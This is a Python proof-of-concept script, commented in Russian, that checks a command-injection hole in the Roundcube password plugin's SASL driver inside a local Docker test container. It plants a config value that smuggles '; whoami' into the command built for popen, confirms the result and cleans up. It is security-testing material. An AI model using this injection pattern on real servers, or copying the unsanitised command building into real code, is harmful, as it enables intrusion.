#!/usr/bin/env python3
"""
Реальная проверка Command Injection в sasl.php
"""
import subprocess
import time

CONTAINER = "roundcube_test"

def docker_exec(cmd):
    result = subprocess.run(
        ["wsl", "docker", "exec", CONTAINER, "sh", "-c", cmd],
        capture_output=True, text=True
    )
    return result.stdout.strip()

print("="*60)
print("ТЕСТ COMMAND INJECTION В ROUNDCUBE PASSWORD PLUGIN")
print("="*60)

# ШАГ 1: Создаем конфиг с payload
print("\n[Шаг 1] Создаю конфиг с payload...")
payload = "; whoami > /tmp/injected.txt; echo COMMAND_EXECUTED >> /tmp/injected.txt"

config = f"""<?php
\\$config['plugins'][] = 'password';
\\$config['password_driver'] = 'sasl';
\\$config['password_saslpasswd_args'] = '{payload}';
?>"""

docker_exec(f"echo '{config}' > /var/www/html/config/test_inject.inc.php")
docker_exec("echo '    include(__DIR__ . \"/test_inject.inc.php\");' >> /var/www/html/config/config.inc.php")
print("[OK] Config sozdан")

# ШАГ 2: Показываем что в конфиге
print("\n[Шаг 2] Конфиг содержит:")
conf = docker_exec("cat /var/www/html/config/test_inject.inc.php")
print(conf)

# ШАГ 3: Симулируем код из sasl.php
print("\n[Шаг 3] Симулирую код из sasl.php...")

test_code = """php -r '
include("/var/www/html/config/config.inc.php");
\\$curdir = "/var/www/html/plugins/password/helpers";
\\$username = escapeshellarg("testuser");
\\$args = \\$config["password_saslpasswd_args"];

echo "=== КОМАНДА КОТОРАЯ БУДЕТ ВЫПОЛНЕНА ===\\n";
\\$cmd = "\\$curdir/chgsaslpasswd -p \\$args \\$username";
echo \\$cmd . "\\n\\n";

echo "=== ВЫПОЛНЯЮ ===\\n";
\\$fh = popen(\\$cmd . " 2>&1", "w");
if (\\$fh) {
    fwrite(\\$fh, "newpassword\\n");
    pclose(\\$fh);
}
'"""

result = docker_exec(test_code)
print(result)

# ШАГ 4: Проверяем что команда РЕАЛЬНО выполнилась
print("\n[Шаг 4] Проверяю файл /tmp/injected.txt...")
time.sleep(1)

injected = docker_exec("cat /tmp/injected.txt 2>/dev/null || echo 'НЕТ ФАЙЛА'")
print(f"Содержимое файла:\n{injected}")

if "root" in injected or "www-data" in injected:
    print("\n" + "="*60)
    print("!!! COMMAND INJECTION ПОДТВЕРЖДЁН !!!")
    print("Команда 'whoami' РЕАЛЬНО выполнилась!")
    print("="*60)
else:
    print("\n[!] Команда не выполнилась")

# Cleanup
print("\n[Cleanup]")
docker_exec("rm -f /tmp/injected.txt")
docker_exec("sed -i '/test_inject.inc.php/d' /var/www/html/config/config.inc.php")
docker_exec("rm -f /var/www/html/config/test_inject.inc.php")
print("[OK] Cleanup done")

